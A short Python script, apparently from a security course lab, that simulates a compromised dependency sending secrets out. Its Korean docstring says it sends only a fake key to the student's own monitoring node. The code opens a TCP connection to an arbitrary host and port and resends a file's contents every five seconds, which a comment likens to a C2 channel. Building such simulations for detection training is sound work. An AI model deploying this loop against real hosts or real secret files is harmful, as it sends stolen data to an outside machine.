#!/usr/bin/env python3
"""[모의 침해 코드 - 과제용] 감염된 의존성이 시크릿을 외부로 보내는 상황을 흉내 낸다.

- 보내는 값은 inject.sh 가 그 자리에서 만든 '가짜' 키다. 실제 시크릿은 읽지 않는다.
- 목적지는 본인 환경의 mon 노드(공격자 서버 역할)뿐이다. 외부 시스템으로는 보내지 않는다.
- systemd 임시 유닛(yoe-sim-exfil)으로 돌며 cleanup.sh 로 지운다.
"""
import socket
import sys
import time
from datetime import datetime, timezone

host, port, path = sys.argv[1], int(sys.argv[2]), sys.argv[3]
payload = open(path, "rb").read()

while True:
    try:
        with socket.create_connection((host, port), timeout=3) as s:
            print(f"{datetime.now(timezone.utc).isoformat()} connected {host}:{port}", flush=True)
            while True:  # C2 채널처럼 연결을 유지한 채 5초마다 보낸다
                s.sendall(payload)
                time.sleep(5)
    except OSError as exc:
        print(f"{datetime.now(timezone.utc).isoformat()} send failed: {exc}", flush=True)
        time.sleep(5)
